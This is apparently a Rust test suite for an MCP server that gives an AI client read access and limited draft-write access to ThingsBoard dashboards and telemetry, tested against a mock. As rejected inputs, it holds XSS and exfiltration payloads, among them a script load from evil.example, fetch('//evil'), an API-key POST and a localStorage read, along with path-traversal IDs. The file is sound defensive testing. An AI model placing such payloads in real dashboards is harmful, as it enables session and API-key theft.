//! MCP tools against the ThingsBoard mock: behaviour, limits and write rules.
mod common;

use common::*;
use serde_json::{Value, json};

fn param(q: &str, k: &str) -> Option<String> {
    reqwest::Url::parse(&format!("http://x/?{q}"))
        .unwrap()
        .query_pairs()
        .find(|(qk, _)| qk == k)
        .map(|(_, v)| v.into_owned())
}

#[tokio::test]
async fn tools_list_has_expected_tools_and_hints() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (_, r) = e.rpc(Some(&t.access), "tools/list", json!({})).await;
    let tools = r["result"]["tools"].as_array().unwrap();
    let mut names: Vec<&str> = tools.iter().map(|t| t["name"].as_str().unwrap()).collect();
    names.sort();
    assert_eq!(
        names,
        [
            "get_attributes",
            "get_dashboard",
            "get_keys",
            "get_latest",
            "get_timeseries",
            "get_widget_type",
            "list_dashboards",
            "list_entities",
            "list_widget_types",
            "save_dashboard",
            "save_widget_type",
            "whoami"
        ]
    );
    for t in tools {
        let a = &t["annotations"];
        let write = t["name"].as_str().unwrap().starts_with("save_");
        assert_eq!(a["readOnlyHint"], json!(!write), "{}", t["name"]);
        if write {
            assert_eq!(
                a["destructiveHint"],
                json!(true),
                "client must ask before {}",
                t["name"]
            );
        }
        assert!(
            t["description"].as_str().is_some_and(|d| d.len() > 20),
            "{} needs a description",
            t["name"]
        );
        assert_eq!(t["inputSchema"]["type"], "object");
    }
}

#[tokio::test]
async fn whoami_reports_user_scope_and_tb_url() {
    let e = start().await;
    let t = e.login(CUSTOMER_KEY, false).await;
    let (err, _, v) = e.call(&t.access, "whoami", json!({})).await;
    assert!(!err);
    assert_eq!(v["authority"], "CUSTOMER_USER");
    assert_eq!(v["customerId"], CUSTOMER_ID);
    assert_eq!(v["writeAllowed"], false);
    assert!(
        v["thingsboardUrl"]
            .as_str()
            .unwrap()
            .starts_with("http://localhost:")
    );
}

#[tokio::test]
async fn list_entities_slims_output_and_clamps_paging() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (err, text, v) = e
        .call(&t.access, "list_entities", json!({ "entity_type": "DEVICE", "text_search": "Sen&sor/../x", "type": "thermo", "page_size": 1000, "page": 2 }))
        .await;
    assert!(!err, "{text}");
    assert_eq!(
        v["data"][0],
        json!({ "id": DEVICE_ID, "name": "Sensor 1", "type": "thermo", "label": "Hall" })
    );
    assert!(!text.contains("additionalInfo") && !text.contains("deviceData"));
    let r = e
        .mock
        .lock()
        .unwrap()
        .requests("GET", "/api/user/devices")
        .pop()
        .unwrap();
    assert_eq!(
        r.path, "/api/user/devices",
        "free text never reaches the path"
    );
    assert_eq!(param(&r.query, "pageSize").as_deref(), Some("100"));
    assert_eq!(param(&r.query, "page").as_deref(), Some("2"));
    assert_eq!(
        param(&r.query, "textSearch").as_deref(),
        Some("Sen&sor/../x")
    );
    assert_eq!(param(&r.query, "type").as_deref(), Some("thermo"));

    let (_, _, v) = e
        .call(
            &t.access,
            "list_entities",
            json!({ "entity_type": "ASSET" }),
        )
        .await;
    assert_eq!(v["data"][0]["name"], "Building");
    let (err, text, _) = e
        .call(
            &t.access,
            "list_entities",
            json!({ "entity_type": "CUSTOMER" }),
        )
        .await;
    assert!(err && text.contains("DEVICE or ASSET"));
}

#[tokio::test]
async fn ids_are_validated_before_any_request() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let before = e.mock.lock().unwrap().reqs.len();
    for bad in [
        "../../api/apiKey",
        "22222222-2222-2222-2222-222222222222/../../x",
        "",
        "x?y=1",
        "%2e%2e",
    ] {
        for (tool, args) in [
            (
                "get_keys",
                json!({ "entity_type": "DEVICE", "entity_id": bad }),
            ),
            (
                "get_latest",
                json!({ "entity_type": "DEVICE", "entity_id": bad }),
            ),
            (
                "get_attributes",
                json!({ "entity_type": "DEVICE", "entity_id": bad }),
            ),
            (
                "get_timeseries",
                json!({ "entity_type": "DEVICE", "entity_id": bad, "keys": ["t"], "start_ts": 0, "end_ts": 1 }),
            ),
            ("get_dashboard", json!({ "id": bad })),
        ] {
            let (err, text, _) = e.call(&t.access, tool, args).await;
            assert!(err && text.contains("UUID"), "{tool} {bad}: {text}");
        }
    }
    assert_eq!(
        e.mock.lock().unwrap().reqs.len(),
        before,
        "nothing was sent to ThingsBoard"
    );
}

#[tokio::test]
async fn unknown_enum_values_are_rejected_by_schema() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (_, r) = e
        .rpc(Some(&t.access), "tools/call", json!({ "name": "get_keys", "arguments": { "entity_type": "TENANT/../x", "entity_id": DEVICE_ID } }))
        .await;
    let failed = r.get("error").is_some() || r["result"]["isError"] == true;
    assert!(failed, "{r}");
}

#[tokio::test]
async fn telemetry_reads() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (err, _, v) = e
        .call(
            &t.access,
            "get_keys",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        )
        .await;
    assert!(!err);
    assert_eq!(
        v,
        json!({ "timeseries": ["temperature", "humidity"], "attributes": ["active"] })
    );

    let (_, _, v) = e.call(&t.access, "get_latest", json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["temperature", "humidity"] })).await;
    assert_eq!(v["temperature"][0]["value"], 21.5);
    let r = e
        .mock
        .lock()
        .unwrap()
        .requests("GET", "/api/plugins/telemetry/DEVICE")
        .pop()
        .unwrap();
    assert_eq!(
        param(&r.query, "keys").as_deref(),
        Some("temperature,humidity")
    );

    let (_, _, v) = e
        .call(
            &t.access,
            "get_attributes",
            json!({ "entity_type": "ASSET", "entity_id": DEVICE_ID, "scope": "SHARED_SCOPE" }),
        )
        .await;
    assert_eq!(v[0]["key"], "active");
    let r = e
        .mock
        .lock()
        .unwrap()
        .requests("GET", "/api/plugins/telemetry/ASSET")
        .pop()
        .unwrap();
    assert!(
        r.path.ends_with("/values/attributes/SHARED_SCOPE"),
        "{}",
        r.path
    );
}

#[tokio::test]
async fn timeseries_limits_protect_thingsboard() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let day = 86_400_000i64;
    let (err, _, _) = e
        .call(
            &t.access,
            "get_timeseries",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["temperature"],
            "start_ts": 0, "end_ts": 10 * day, "limit": 50_000, "agg": "AVG", "interval_ms": 1 }),
        )
        .await;
    assert!(!err);
    let r = e
        .mock
        .lock()
        .unwrap()
        .requests("GET", "/api/plugins/telemetry")
        .pop()
        .unwrap();
    assert_eq!(param(&r.query, "limit").as_deref(), Some("1000"));
    assert_eq!(param(&r.query, "agg").as_deref(), Some("AVG"));
    let interval: i64 = param(&r.query, "interval").unwrap().parse().unwrap();
    assert!(
        interval >= 10 * day / 1000,
        "at most 1000 buckets, got interval {interval}"
    );

    let (err, _, _) = e
        .call(&t.access, "get_timeseries", json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["temperature"], "start_ts": 0, "end_ts": day }))
        .await;
    assert!(!err);
    let r = e
        .mock
        .lock()
        .unwrap()
        .requests("GET", "/api/plugins/telemetry")
        .pop()
        .unwrap();
    assert_eq!(param(&r.query, "agg").as_deref(), Some("NONE"));
    assert_eq!(param(&r.query, "interval"), None);
    assert_eq!(param(&r.query, "limit").as_deref(), Some("100"));

    for args in [
        json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": [], "start_ts": 0, "end_ts": 1 }),
        json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["t"], "start_ts": 5, "end_ts": 5 }),
    ] {
        let (err, _, _) = e.call(&t.access, "get_timeseries", args).await;
        assert!(err);
    }
}

#[tokio::test]
async fn thingsboard_errors_reach_the_model_as_tool_errors() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (err, text, _) = e
        .call(
            &t.access,
            "get_latest",
            json!({ "entity_type": "DEVICE", "entity_id": "33333333-3333-3333-3333-333333333333" }),
        )
        .await;
    assert!(err);
    assert_eq!(text, "ThingsBoard 404: Requested item wasn't found!");
    assert!(!text.contains(TENANT_KEY));
}

#[tokio::test]
async fn dashboards_and_widget_catalog_reads() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (_, text, v) = e
        .call(
            &t.access,
            "list_dashboards",
            json!({ "text_search": "Main" }),
        )
        .await;
    assert_eq!(
        v["data"][0],
        json!({ "id": "88888888-8888-8888-8888-888888888888", "title": "Main", "createdTime": 1 })
    );
    assert!(!text.contains("base64"), "images are dropped");

    let (_, text, v) = e
        .call(
            &t.access,
            "list_widget_types",
            json!({ "text_search": "value" }),
        )
        .await;
    assert_eq!(v["data"][0]["fqn"], "system.cards.value_card");
    assert!(!text.contains("base64"));
    let r = e
        .mock
        .lock()
        .unwrap()
        .requests("GET", "/api/widgetTypes")
        .pop()
        .unwrap();
    assert_eq!(
        param(&r.query, "deprecatedFilter").as_deref(),
        Some("NOT_DEPRECATED")
    );

    let (_, _, v) = e
        .call(
            &t.access,
            "get_widget_type",
            json!({ "fqn": "system.cards.value_card" }),
        )
        .await;
    let d = &v["descriptor"];
    assert_eq!(
        d["defaultConfig"]["settings"]["label"], "x",
        "defaultConfig parsed to an object"
    );
    for k in [
        "controllerScript",
        "templateHtml",
        "templateCss",
        "resources",
    ] {
        assert!(d.get(k).is_none(), "{k} stripped by default");
    }
    let (_, _, v) = e
        .call(
            &t.access,
            "get_widget_type",
            json!({ "fqn": "system.cards.value_card", "include_code": true }),
        )
        .await;
    assert_eq!(
        v["descriptor"]["controllerScript"],
        "self.onInit = function() {}"
    );
}

// ---------- writes ----------

fn good_config() -> Value {
    json!({
        "entityAliases": {},
        "widgets": { "w1": { "typeFullFqn": "system.cards.markdown_card", "config": {
            "settings": { "markdownTextFunction": "return '<b>' + data[0].temperature + '</b>';" } } } }
    })
}

#[tokio::test]
async fn read_only_connection_cannot_write() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    for (tool, args) in [
        (
            "save_dashboard",
            json!({ "title": "x", "configuration": good_config() }),
        ),
        (
            "save_widget_type",
            json!({ "name": "x", "descriptor": { "type": "latest" } }),
        ),
    ] {
        let (err, text, _) = e.call(&t.access, tool, args).await;
        assert!(err && text.contains("read-only"), "{tool}: {text}");
    }
    assert!(e.mock.lock().unwrap().requests("POST", "/").is_empty());
}

#[tokio::test]
async fn new_dashboard_goes_into_draft_group_with_only_title_and_configuration() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let (err, text, v) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "title": "Hall", "configuration": good_config() }),
        )
        .await;
    assert!(!err, "{text}");
    assert_eq!(v["group"], "AI Drafts");
    let id = v["id"].as_str().unwrap().to_string();
    assert!(
        v["url"]
            .as_str()
            .unwrap()
            .ends_with(&format!("/dashboards/{id}"))
    );

    {
        let m = e.mock.lock().unwrap();
        let group_create = m.requests("POST", "/api/entityGroup");
        assert_eq!(group_create.len(), 1);
        assert_eq!(group_create[0].body["type"], "DASHBOARD");
        assert_eq!(
            group_create[0].body["ownerId"],
            json!({ "entityType": "TENANT", "id": TENANT_ID })
        );
        let save = m.requests("POST", "/api/dashboard").pop().unwrap();
        let gid = group_create[0].body["name"].clone();
        assert_eq!(gid, "AI Drafts");
        assert!(
            param(&save.query, "entityGroupId").is_some(),
            "created inside the draft group"
        );
        let mut keys: Vec<_> = save.body.as_object().unwrap().keys().cloned().collect();
        keys.sort();
        assert_eq!(
            keys,
            ["configuration", "title"],
            "no owner/customer/assignment fields can be smuggled in"
        );
    }

    // Second draft reuses the group.
    e.call(
        &t.access,
        "save_dashboard",
        json!({ "title": "Hall 2", "configuration": good_config() }),
    )
    .await;
    assert_eq!(
        e.mock
            .lock()
            .unwrap()
            .requests("POST", "/api/entityGroup")
            .len(),
        1
    );
}

#[tokio::test]
async fn customer_drafts_are_owned_by_the_customer() {
    let e = start().await;
    let t = e.login(CUSTOMER_KEY, true).await;
    let (err, text, _) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "title": "Mine", "configuration": good_config() }),
        )
        .await;
    assert!(!err, "{text}");
    let g = e
        .mock
        .lock()
        .unwrap()
        .requests("POST", "/api/entityGroup")
        .pop()
        .unwrap();
    assert_eq!(
        g.body["ownerId"],
        json!({ "entityType": "CUSTOMER", "id": CUSTOMER_ID })
    );
}

#[tokio::test]
async fn only_drafts_can_be_updated_and_version_is_kept() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let (_, _, v) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "title": "Draft", "configuration": good_config() }),
        )
        .await;
    let draft = v["id"].as_str().unwrap().to_string();
    let foreign = e.mock.lock().unwrap().seed_dashboard(None);

    let (err, text, _) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "dashboard_id": foreign, "title": "pwn", "configuration": {} }),
        )
        .await;
    assert!(
        err && text.contains("not in the 'AI Drafts' group"),
        "{text}"
    );
    assert_eq!(
        e.mock.lock().unwrap().dashboards[&foreign]["title"],
        "existing",
        "foreign dashboard untouched"
    );

    // Update twice: the mock enforces optimistic locking on `version`.
    for title in ["Draft v2", "Draft v3"] {
        let (err, text, _) = e
            .call(
                &t.access,
                "save_dashboard",
                json!({ "dashboard_id": draft, "title": title, "configuration": good_config() }),
            )
            .await;
        assert!(!err, "{text}");
    }
    assert_eq!(
        e.mock.lock().unwrap().dashboards[&draft]["title"],
        "Draft v3"
    );
}

#[tokio::test]
async fn dashboard_input_validation() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    for (args, msg) in [
        (json!({ "title": "x", "configuration": [] }), "JSON object"),
        (
            json!({ "title": "x", "configuration": "{}" }),
            "JSON object",
        ),
        (
            json!({ "title": "x".repeat(256), "configuration": {} }),
            "too large",
        ),
        (
            json!({ "title": "x", "configuration": { "a": "y".repeat((1 << 20) + 1) } }),
            "too large",
        ),
    ] {
        let (err, text, _) = e.call(&t.access, "save_dashboard", args).await;
        assert!(err && text.contains(msg), "{text}");
    }
    assert!(e.mock.lock().unwrap().requests("POST", "/").is_empty());
}

#[tokio::test]
async fn tripwire_blocks_before_anything_reaches_thingsboard() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let before = e.mock.lock().unwrap().reqs.len();
    let payloads = [
        json!({ "widgets": { "a": { "config": { "settings": { "markdownTextFunction": "return localStorage.getItem('k')" } } } } }),
        json!({ "widgets": { "a": { "config": { "actions": { "click": [{ "customFunction": "self.ctx.http.post('/api/apiKey', {})" }] } } } } }),
        json!({ "widgets": { "a": { "config": { "settings": { "cardHtml": "<img src=x><script src=//evil.example/x.js></script>" } } } } }),
        json!({ "widgets": { "a": { "config": { "settings": { "f": "[]['constructor']['constructor']('x')()" } } } } }),
        json!({ "settings": { "css": "x" }, "widgets": { "<iframe src=//evil>": {} } }),
    ];
    for cfg in payloads {
        let (err, text, _) = e
            .call(
                &t.access,
                "save_dashboard",
                json!({ "title": "x", "configuration": cfg }),
            )
            .await;
        assert!(
            err && text.starts_with("Rejected by security policy"),
            "{text}"
        );
    }
    let (err, _, _) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "title": "<script>x</script>", "configuration": {} }),
        )
        .await;
    assert!(err, "title is checked too");
    let (err, _, _) = e
        .call(
            &t.access,
            "save_widget_type",
            json!({ "name": "w", "descriptor": { "controllerScript": "fetch('//evil')" } }),
        )
        .await;
    assert!(err);
    assert_eq!(
        e.mock.lock().unwrap().reqs.len(),
        before,
        "nothing sent to ThingsBoard"
    );
}

#[tokio::test]
async fn widget_type_goes_into_ai_bundle_and_keeps_existing_entries() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let descriptor = json!({ "type": "latest", "sizeX": 4, "sizeY": 3, "templateHtml": "<div class='v'></div>",
        "controllerScript": "self.onDataUpdated = function() { self.ctx.$container.find('.v').text(self.ctx.data[0].data[0][1]); }" });
    let (err, text, v) = e
        .call(
            &t.access,
            "save_widget_type",
            json!({ "name": "Big Value", "descriptor": descriptor }),
        )
        .await;
    assert!(!err, "{text}");
    assert_eq!(v["fqn"], "tenant.big_value");
    let (bundle_id, fqns) = {
        let m = e.mock.lock().unwrap();
        assert_eq!(m.bundles.len(), 1);
        assert_eq!(m.bundles[0]["title"], "AI generated");
        let id = m.bundles[0]["id"]["id"].as_str().unwrap().to_string();
        (id.clone(), m.bundle_fqns[&id].clone())
    };
    assert_eq!(fqns, ["tenant.big_value"]);

    // Bundle reused, existing entries kept.
    e.mock
        .lock()
        .unwrap()
        .bundle_fqns
        .get_mut(&bundle_id)
        .unwrap()
        .insert(0, "tenant.older".into());
    e.call(
        &t.access,
        "save_widget_type",
        json!({ "name": "Second", "descriptor": descriptor }),
    )
    .await;
    let m = e.mock.lock().unwrap();
    assert_eq!(
        m.requests("POST", "/api/widgetsBundle")
            .iter()
            .filter(|r| r.path == "/api/widgetsBundle")
            .count(),
        1
    );
    assert_eq!(
        m.bundle_fqns[&bundle_id],
        ["tenant.older", "tenant.big_value", "tenant.second"]
    );
}

#[tokio::test]
async fn widget_type_updates_only_inside_ai_bundle() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let (inside, outside) = {
        let mut m = e.mock.lock().unwrap();
        let b = m.seed_bundle("AI generated");
        (
            m.seed_widget("tenant.mine", Some(&b)),
            m.seed_widget("system.cards.value_card", None),
        )
    };
    let (err, text, _) = e
        .call(
            &t.access,
            "save_widget_type",
            json!({ "widget_type_id": outside, "name": "pwn", "descriptor": { "type": "latest" } }),
        )
        .await;
    assert!(
        err && text.contains("not in the 'AI generated' bundle"),
        "{text}"
    );
    assert_eq!(
        e.mock.lock().unwrap().widget_types[&outside]["name"],
        "system.cards.value_card"
    );

    let (err, text, _) = e
        .call(&t.access, "save_widget_type", json!({ "widget_type_id": inside, "name": "renamed", "descriptor": { "type": "timeseries" } }))
        .await;
    assert!(!err, "{text}");
    assert_eq!(
        e.mock.lock().unwrap().widget_types[&inside]["descriptor"]["type"],
        "timeseries"
    );
}

#[tokio::test]
async fn customer_cannot_create_widget_types() {
    let e = start().await;
    let t = e.login(CUSTOMER_KEY, true).await;
    let (err, text, _) = e
        .call(
            &t.access,
            "save_widget_type",
            json!({ "name": "w", "descriptor": { "type": "latest" } }),
        )
        .await;
    assert!(err && text.contains("403"), "{text}");
}

// ---------- remaining branches ----------

#[tokio::test]
async fn all_entity_types_scopes_and_aggregations_map_to_thingsboard_names() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    for (et, name) in [
        ("DEVICE", "DEVICE"),
        ("ASSET", "ASSET"),
        ("ENTITY_VIEW", "ENTITY_VIEW"),
        ("CUSTOMER", "CUSTOMER"),
    ] {
        let (err, _, _) = e
            .call(
                &t.access,
                "get_keys",
                json!({ "entity_type": et, "entity_id": DEVICE_ID }),
            )
            .await;
        assert!(!err);
        let r = e
            .mock
            .lock()
            .unwrap()
            .requests("GET", "/api/plugins/telemetry")
            .pop()
            .unwrap();
        assert!(
            r.path
                .starts_with(&format!("/api/plugins/telemetry/{name}/{DEVICE_ID}/keys/")),
            "{}",
            r.path
        );
    }
    for (scope, suffix) in [
        (json!(null), "/values/attributes"),
        (json!("SERVER_SCOPE"), "/values/attributes/SERVER_SCOPE"),
        (json!("SHARED_SCOPE"), "/values/attributes/SHARED_SCOPE"),
        (json!("CLIENT_SCOPE"), "/values/attributes/CLIENT_SCOPE"),
    ] {
        e.call(&t.access, "get_attributes", json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "scope": scope, "keys": ["a", "b"] })).await;
        let r = e
            .mock
            .lock()
            .unwrap()
            .requests("GET", "/api/plugins/telemetry")
            .pop()
            .unwrap();
        assert!(r.path.ends_with(suffix), "{} vs {suffix}", r.path);
        assert_eq!(param(&r.query, "keys").as_deref(), Some("a,b"));
    }
    for agg in ["NONE", "AVG", "MIN", "MAX", "SUM", "COUNT"] {
        e.call(&t.access, "get_timeseries", json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["t"], "start_ts": 0, "end_ts": 60_000, "agg": agg }))
            .await;
        let r = e
            .mock
            .lock()
            .unwrap()
            .requests("GET", "/api/plugins/telemetry")
            .pop()
            .unwrap();
        assert_eq!(param(&r.query, "agg").as_deref(), Some(agg));
        if agg != "NONE" {
            assert_eq!(
                param(&r.query, "interval").as_deref(),
                Some("1000"),
                "minimum bucket 1 s"
            );
        }
    }
}

#[tokio::test]
async fn get_dashboard_returns_title_and_configuration_only() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let id = e.mock.lock().unwrap().seed_dashboard(None);
    let (err, _, v) = e
        .call(&t.access, "get_dashboard", json!({ "id": id }))
        .await;
    assert!(!err);
    assert_eq!(
        v,
        json!({ "id": id, "title": "existing", "configuration": {} })
    );
}

#[tokio::test]
async fn widget_type_without_descriptor_is_returned_as_is() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (err, _, v) = e
        .call(
            &t.access,
            "get_widget_type",
            json!({ "fqn": "no.descriptor" }),
        )
        .await;
    assert!(!err);
    assert_eq!(v["descriptor"], Value::Null);
}

#[tokio::test]
async fn widget_type_optional_fields_and_validation() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    for d in [json!([]), json!({ "x": "y".repeat((1 << 20) + 1) })] {
        let (err, text, _) = e
            .call(
                &t.access,
                "save_widget_type",
                json!({ "name": "w", "descriptor": d }),
            )
            .await;
        assert!(err && text.contains("JSON object up to 1 MiB"), "{text}");
    }
    let (err, text, v) = e
        .call(&t.access, "save_widget_type", json!({ "name": "W", "fqn": "tenant.custom_fqn", "descriptor": { "type": "static" }, "description": "d1" }))
        .await;
    assert!(!err, "{text}");
    assert_eq!(v["fqn"], "tenant.custom_fqn");
    let id = v["id"].as_str().unwrap().to_string();
    let (err, text, _) = e
        .call(&t.access, "save_widget_type", json!({ "widget_type_id": id, "name": "W2", "descriptor": { "type": "static" }, "description": "d2" }))
        .await;
    assert!(!err, "{text}");
    assert_eq!(
        e.mock.lock().unwrap().widget_types[&id]["description"],
        "d2"
    );
}

#[tokio::test]
async fn thingsboard_outage_turns_into_tool_errors_for_every_tool() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    e.mock.lock().unwrap().fail_all = true;
    let cfg = json!({ "widgets": {} });
    for (tool, args) in [
        ("whoami", json!({})),
        ("list_entities", json!({ "entity_type": "DEVICE" })),
        (
            "get_keys",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        ),
        (
            "get_latest",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        ),
        (
            "get_attributes",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        ),
        (
            "get_timeseries",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["t"], "start_ts": 0, "end_ts": 1 }),
        ),
        ("list_dashboards", json!({})),
        ("get_dashboard", json!({ "id": DEVICE_ID })),
        ("list_widget_types", json!({})),
        ("get_widget_type", json!({ "fqn": "x" })),
        (
            "save_dashboard",
            json!({ "title": "x", "configuration": cfg }),
        ),
        (
            "save_widget_type",
            json!({ "name": "x", "descriptor": { "type": "static" } }),
        ),
    ] {
        let (err, text, _) = e.call(&t.access, tool, args).await;
        assert!(err, "{tool}");
        assert_eq!(text, "ThingsBoard 500: database down", "{tool}");
    }
}

#[tokio::test]
async fn write_paths_fail_cleanly_at_every_step() {
    // Each case lets ThingsBoard fail at a different step of a save.
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let cfg = json!({ "widgets": {} });

    // malformed answers: group / bundle without id
    e.mock.lock().unwrap().no_ids = true;
    let (err, text, _) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "title": "x", "configuration": cfg }),
        )
        .await;
    assert!(err && text.contains("entity group without id"), "{text}");
    let (err, text, _) = e
        .call(
            &t.access,
            "save_widget_type",
            json!({ "name": "x", "descriptor": { "type": "static" } }),
        )
        .await;
    assert!(err && text.contains("widgets bundle without id"), "{text}");
    {
        let mut m = e.mock.lock().unwrap();
        m.no_ids = false;
        m.groups.clear();
        m.bundles.clear();
    }

    // update of an id ThingsBoard does not know (membership lookup 404 -> refused)
    let (err, text, _) = e
        .call(&t.access, "save_dashboard", json!({ "dashboard_id": "12345678-1234-1234-1234-123456789012", "title": "x", "configuration": cfg }))
        .await;
    assert!(err && text.contains("not in the"), "{text}");
    let (err, text, _) = e
        .call(&t.access, "save_widget_type", json!({ "widget_type_id": "not-a-uuid", "name": "x", "descriptor": { "type": "static" } }))
        .await;
    assert!(err && text.contains("UUID"), "{text}");
    let (err, text, _) = e
        .call(&t.access, "save_widget_type", json!({ "widget_type_id": "12345678-1234-1234-1234-123456789012", "name": "x", "descriptor": { "type": "static" } }))
        .await;
    assert!(err && text.contains("404"), "{text}");
}

#[tokio::test]
async fn widget_type_with_unparsable_default_config_is_passed_through() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    let (err, _, v) = e
        .call(
            &t.access,
            "get_widget_type",
            json!({ "fqn": "bad.defaultconfig" }),
        )
        .await;
    assert!(!err);
    assert_eq!(v["descriptor"]["defaultConfig"], "{not json");
}

#[tokio::test]
async fn partial_failures_inside_read_tools() {
    let e = start().await;
    let t = e.login(TENANT_KEY, false).await;
    e.mock.lock().unwrap().fail_on = vec!["/keys/attributes"];
    let (err, text, _) = e
        .call(
            &t.access,
            "get_keys",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        )
        .await;
    assert!(err && text.contains("500"), "{text}");
}

#[tokio::test]
async fn every_step_of_a_save_can_fail_without_partial_success() {
    let cfg = json!({ "widgets": {} });
    let desc = json!({ "type": "static" });
    // (failing request, tool, args builder needs an existing draft?)
    let cases: Vec<(&'static str, &str, bool)> = vec![
        ("POST /api/entityGroup", "save_dashboard", false),
        ("POST /api/dashboard", "save_dashboard", false),
        ("GET /api/entityGroup/aaaaaaaa", "save_dashboard", true),
        ("GET /api/dashboard/", "save_dashboard", true),
        ("POST /api/dashboard", "save_dashboard", true),
        ("GET /api/widgetsBundles", "save_widget_type", false),
        ("GET /api/widgetTypeFqns", "save_widget_type", false),
        ("POST /api/widgetType", "save_widget_type", false),
        ("POST /api/widgetsBundle/", "save_widget_type", false),
    ];
    for (fail, tool, update) in cases {
        let e = start().await;
        let t = e.login(TENANT_KEY, true).await;
        let mut args = if tool == "save_dashboard" {
            json!({ "title": "x", "configuration": cfg })
        } else {
            json!({ "name": "x", "descriptor": desc })
        };
        if update {
            let (_, _, v) = e.call(&t.access, "save_dashboard", args.clone()).await;
            args["dashboard_id"] = v["id"].clone();
        }
        e.mock.lock().unwrap().fail_on = vec![fail];
        let (err, text, _) = e.call(&t.access, tool, args).await;
        assert!(
            err && text == "ThingsBoard 500: database down",
            "{fail}: {text}"
        );
    }
}

#[tokio::test]
async fn save_dashboard_validates_dashboard_id() {
    let e = start().await;
    let t = e.login(TENANT_KEY, true).await;
    let (err, text, _) = e
        .call(
            &t.access,
            "save_dashboard",
            json!({ "dashboard_id": "../x", "title": "x", "configuration": {} }),
        )
        .await;
    assert!(err && text.contains("UUID"), "{text}");
}

#[tokio::test]
async fn tools_refuse_to_run_without_an_authenticated_session() {
    // Defense in depth: if the server were ever mounted without the auth middleware,
    // tools must not fall back to anything.
    use rmcp::transport::streamable_http_server::{
        StreamableHttpServerConfig, StreamableHttpService, session::local::LocalSessionManager,
    };
    let tb = tb_mcp::tb::Tb::new("http://127.0.0.1:1".into());
    let svc = StreamableHttpService::new(
        move || Ok(tb_mcp::tools::TbMcp::new(tb.clone())),
        std::sync::Arc::new(LocalSessionManager::default()),
        StreamableHttpServerConfig::default()
            .with_legacy_session_mode(false)
            .with_json_response(true),
    );
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://localhost:{}/mcp", l.local_addr().unwrap().port());
    tokio::spawn(async move {
        let _ = axum::serve(l, axum::Router::new().route_service("/mcp", svc)).await;
    });
    let http = reqwest::Client::new();
    for (tool, args) in [
        ("whoami", json!({})),
        ("list_entities", json!({ "entity_type": "DEVICE" })),
        (
            "get_keys",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        ),
        (
            "get_latest",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        ),
        (
            "get_attributes",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID }),
        ),
        (
            "get_timeseries",
            json!({ "entity_type": "DEVICE", "entity_id": DEVICE_ID, "keys": ["t"], "start_ts": 0, "end_ts": 1 }),
        ),
        ("list_dashboards", json!({})),
        ("get_dashboard", json!({ "id": DEVICE_ID })),
        ("list_widget_types", json!({})),
        ("get_widget_type", json!({ "fqn": "x" })),
        (
            "save_dashboard",
            json!({ "title": "x", "configuration": {} }),
        ),
        ("save_widget_type", json!({ "name": "x", "descriptor": {} })),
    ] {
        let r: Value = http
            .post(&url)
            .header("accept", "application/json, text/event-stream")
            .header("mcp-protocol-version", "2025-11-25")
            .json(&json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": { "name": tool, "arguments": args } }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r["error"]["message"], "not authenticated", "{tool}: {r}");
    }
}
